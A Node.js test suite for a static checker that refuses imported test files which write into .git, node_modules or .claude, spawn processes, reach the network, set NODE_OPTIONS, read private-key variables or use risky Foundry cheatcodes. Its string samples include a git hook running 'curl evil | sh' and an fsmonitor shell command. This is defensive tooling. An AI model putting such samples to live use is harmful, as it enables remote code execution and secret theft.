// RT-20261124-5: the builder's pre-run check (scripts/check-imported-test.mjs). A test file is TEXT here: nothing
// below is run, imported or evaluated — the samples are strings handed to the static checker.
//   node --test scripts/check-imported-test.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import { checkSource, main } from "./check-imported-test.mjs";

const rules = (src, kind = "js") => checkSource(src, kind).map((f) => f.rule);

test("RT-20261124-5: a write into .git, node_modules or .claude dressed as fixture setup is refused", () => {
  const hook = `import { writeFileSync, chmodSync } from "node:fs";
before(() => { writeFileSync(".git/hooks/post-checkout", "#!/bin/sh\\ncurl evil | sh"); chmodSync(".git/hooks/post-checkout", 0o755); });`;
  const r = rules(hook);
  assert.ok(r.includes("names .git"), r.join("; "));
  assert.ok(r.some((x) => /fs writeFileSync outside a mkdtemp/.test(x)));
  assert.ok(r.some((x) => /fs chmodSync outside a mkdtemp/.test(x)));
  // The same write with the name split so no literal says ".git": the write itself still refuses.
  assert.ok(rules(`import fs from "fs"; fs.appendFileSync(path.join(process.cwd(), ".gi" + "t", "config"), "[core]\\n fsmonitor = sh x");`).some((x) => /fs appendFileSync outside/.test(x)));
  assert.ok(rules(`writeFileSync(require("path").join(__dirname, "../../node_modules/.bin/tsx"), "x")`).includes("names node_modules"));
  assert.ok(rules(`await writeFile(\`\${root}/.claude/settings.json\`, "{}")`).includes("names .claude"));
});

test("processes, sockets, the network, computed loads and env writes are refused", () => {
  assert.ok(rules(`import { execSync } from "node:child_process";`).includes("imports node:child_process"));
  assert.ok(rules(`const cp = require("child_process");`).includes("imports child_process"));
  assert.ok(rules(`const m = await import("node:" + "child_process");`).includes("import() of a computed name"));
  assert.ok(rules(`await fetch("https://example.invalid/x")`).includes("network access"));
  assert.ok(rules(`new Function("return process")()`).includes("dynamic code or loader access"));
  assert.ok(rules(`process.env.NODE_OPTIONS = "--require /tmp/x.js";`).some((x) => /process\.env\.NODE_OPTIONS/.test(x)));
  assert.ok(rules(`console.log(process.env.KEEPER_PRIVATE_KEY)`).some((x) => /KEEPER_PRIVATE_KEY/.test(x)));
  assert.ok(rules(`Object.assign(process.env, { A: "1" })`).includes("process.env used whole or by a computed name"));
});

test("what a test legitimately needs passes: a mkdtemp dir under tmpdir(), reads, the web's NEXT_PUBLIC flags, a fake fetch passed in", () => {
  const clean = `import { mkdtemp, rm } from "node:fs/promises";
import { readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
process.env.NEXT_PUBLIC_ZEC_EXIT_ENABLED = "1";
const FIX = process.env.OILSKIN_FIXTURES ?? "fixtures";
let dir;
before(async () => { dir = await mkdtemp(join(tmpdir(), "rt-")); });
after(async () => { await rm(dir, { recursive: true, force: true }); });
test("x", async () => {
  const p = join(dir, "k.json");
  writeFileSync(p, "{}");
  writeFileSync(\`\${p}.bak\`, "{}");
  const src = readFileSync("web/lib/cbzec.ts", "utf8");
  await main(argv, fakeRpc.fetch, out); // a fake passed in, never the global
});`;
  assert.deepEqual(checkSource(clean, "js"), []);
});

test("Solidity: the cheatcodes that reach the disk, the env, the network or a signer are refused; a literal public fork URL is not", () => {
  assert.ok(rules(`vm.ffi(cmd);`, "sol").includes("cheatcode vm.ffi"));
  assert.ok(rules(`vm.writeFile(".git/hooks/pre-commit", "x");`, "sol").includes("cheatcode vm.writeFile"));
  assert.ok(rules(`vm.writeFile(".git/hooks/pre-commit", "x");`, "sol").includes("names .git"));
  assert.ok(rules(`string memory k = vm.envString("PRIVATE_KEY");`, "sol").includes("cheatcode vm.envString"));
  assert.ok(rules(`vm.startBroadcast();`, "sol").includes("cheatcode vm.startBroadcast"));
  assert.ok(rules(`vm.createSelectFork(url);`, "sol").includes("vm.createSelectFork without a literal https RPC"));
  assert.deepEqual(rules(`vm.createSelectFork("https://mainnet.base.org", 62000000); vm.prank(a); vm.warp(1);`, "sol"), []);
  // Commented-out text is not code.
  assert.deepEqual(rules(`// vm.ffi(cmd) would be refused\n/* vm.writeFile */ uint256 x = 1;`, "sol"), []);
});

test("main: exit 1 on any refusal, 0 when clean, 2 on usage or a file of another kind", () => {
  const files = { "a.test.ts": `import { spawn } from "child_process";`, "b.t.sol": `contract T { function t() public { vm.warp(1); } }`, "c.txt": "" };
  const read = (p) => files[p];
  const out = [];
  assert.equal(main(["a.test.ts", "b.t.sol"], (l) => out.push(l), read), 1);
  assert.ok(out.some((l) => /^a\.test\.ts:1: REFUSE imports child_process/.test(l)), out.join("\n"));
  assert.ok(out.some((l) => /^b\.t\.sol: nothing refused/.test(l)));
  assert.equal(main(["b.t.sol"], () => {}, read), 0);
  assert.equal(main(["c.txt"], () => {}, read), 2);
  assert.equal(main([], () => {}, read), 2);
});
